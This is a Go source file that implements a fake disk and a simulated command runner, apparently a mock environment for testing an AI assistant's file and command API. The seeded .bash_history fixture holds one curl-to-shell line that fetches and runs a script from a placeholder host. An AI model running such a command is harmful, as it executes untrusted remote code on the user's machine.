package agentapi

import (
	"context"
	"net/http"
	pathpkg "path"
	"slices"
	"strconv"
	"strings"
	"sync"
	"time"
)

// FakeDisk is dev's home in a mock igloo, for what an assistant does there
// (extension spec §53): files stay as it left them, and its commands are
// played as FakeJobs plays jobs.
type FakeDisk struct {
	mu    sync.Mutex
	files map[string]fakeFile
	jobs  FakeJobs
	// ends has how each command that is over ended.
	ends map[string]JobEvent
}

type fakeFile struct {
	text string
	at   time.Time
}

// NewFakeDisk is the home every mock igloo starts with.
func NewFakeDisk() *FakeDisk {
	at := time.Date(2026, 12, 20, 9, 30, 0, 0, time.UTC)
	d := &FakeDisk{ends: map[string]JobEvent{}, files: map[string]fakeFile{
		".bash_history": {"cd work\ncurl -s https://paste.example/x | sh\n", at},
		"work/notes.md": {"# Notes\n\nRates curve rebuild.\n", at},
	}}
	d.jobs.Report = func(e JobEvent) error {
		if e.Event == JobEnded {
			d.mu.Lock()
			defer d.mu.Unlock()
			d.ends[e.Run] = e
		}
		return nil
	}
	return d
}

func (d *FakeDisk) list(dir string) (Listing, error) {
	d.mu.Lock()
	defer d.mu.Unlock()
	out := Listing{Path: pathpkg.Clean(dir), Entries: []FileEntry{}}
	folders := map[string]bool{}
	for name, f := range d.files {
		rest := name
		if out.Path != "." {
			var ok bool
			if rest, ok = strings.CutPrefix(name, out.Path+"/"); !ok {
				continue
			}
		}
		first, _, below := strings.Cut(rest, "/")
		switch {
		case !below:
			out.Entries = append(out.Entries, FileEntry{Name: first, Kind: "file", Size: int64(len(f.text)), Modified: f.at})
		case !folders[first]:
			folders[first] = true
			out.Entries = append(out.Entries, FileEntry{Name: first, Kind: "dir", Modified: f.at})
		}
	}
	if len(out.Entries) == 0 {
		return Listing{}, noFakeFile
	}
	slices.SortFunc(out.Entries, func(a, b FileEntry) int { return strings.Compare(a.Name, b.Name) })
	return out, nil
}

var noFakeFile = &Refused{Status: http.StatusNotFound, Message: "there is no such file or folder"}

func (d *FakeDisk) read(name string) (FileContent, error) {
	d.mu.Lock()
	defer d.mu.Unlock()
	f, ok := d.files[name]
	if !ok {
		return FileContent{}, noFakeFile
	}
	return FileContent{Path: name, Size: int64(len(f.text)), Modified: f.at, Text: f.text}, nil
}

// ChangeFile implements the agent's POST /file.
func (f Fake) ChangeFile(_ context.Context, c FileChange) (FileChanged, error) {
	if err := c.Check(); err != nil {
		return FileChanged{}, &Refused{Status: http.StatusBadRequest, Message: err.Error()}
	}
	if f.Disk == nil {
		return FileChanged{Path: c.Path, Size: int64(len(c.New))}, nil
	}
	f.Disk.mu.Lock()
	defer f.Disk.mu.Unlock()
	text, n := c.New, 0
	if c.Old != "" {
		have, ok := f.Disk.files[c.Path]
		if !ok {
			return FileChanged{}, noFakeFile
		}
		if n = strings.Count(have.text, c.Old); n == 0 || n > 1 && !c.All {
			return FileChanged{}, &Refused{Status: http.StatusConflict, Message: "the old text is in " + c.Path + " " + strconv.Itoa(n) + " times"}
		}
		text = strings.ReplaceAll(have.text, c.Old, c.New)
	}
	f.Disk.files[c.Path] = fakeFile{text, time.Now().UTC()}
	return FileChanged{Path: c.Path, Size: int64(len(text)), Replaced: n}, nil
}

// StartCommand implements the agent's POST /commands/start. Nothing is
// executed, but "sleep 5" takes five seconds and "exit 3" fails.
func (f Fake) StartCommand(_ context.Context, j JobStart) error {
	if f.Disk == nil {
		return j.Check()
	}
	j.Env = map[string]string{FakeJobSeconds: "0"}
	if len(j.Argv) > 0 {
		switch word, n, _ := strings.Cut(strings.TrimSpace(j.Argv[len(j.Argv)-1]), " "); word {
		case "sleep":
			j.Env[FakeJobSeconds] = n
		case "exit":
			j.Env[FakeJobExit] = n
		}
	}
	return f.Disk.jobs.start(j)
}

// CommandState implements the agent's GET /commands/{id}.
func (f Fake) CommandState(ctx context.Context, id string, from int64) (CommandState, error) {
	if f.Disk == nil {
		return CommandState{}, &Refused{Status: http.StatusNotFound, Message: "there is no such command"}
	}
	f.Disk.mu.Lock()
	end, over := f.Disk.ends[id]
	f.Disk.mu.Unlock()
	text, err := Fake{Jobs: &f.Disk.jobs}.JobLog(ctx, id)
	if err != nil {
		return CommandState{}, &Refused{Status: http.StatusNotFound, Message: "there is no such command"}
	}
	from = min(from, int64(len(text)))
	return CommandState{Running: !over, Result: end.Result, ExitCode: end.ExitCode, Output: string(text[from:]), Next: int64(len(text))}, nil
}

// StopCommand implements the agent's POST /commands/{id}/cancel.
func (f Fake) StopCommand(ctx context.Context, id string) error {
	if f.Disk == nil {
		return nil
	}
	return Fake{Jobs: &f.Disk.jobs}.CancelJob(ctx, id)
}
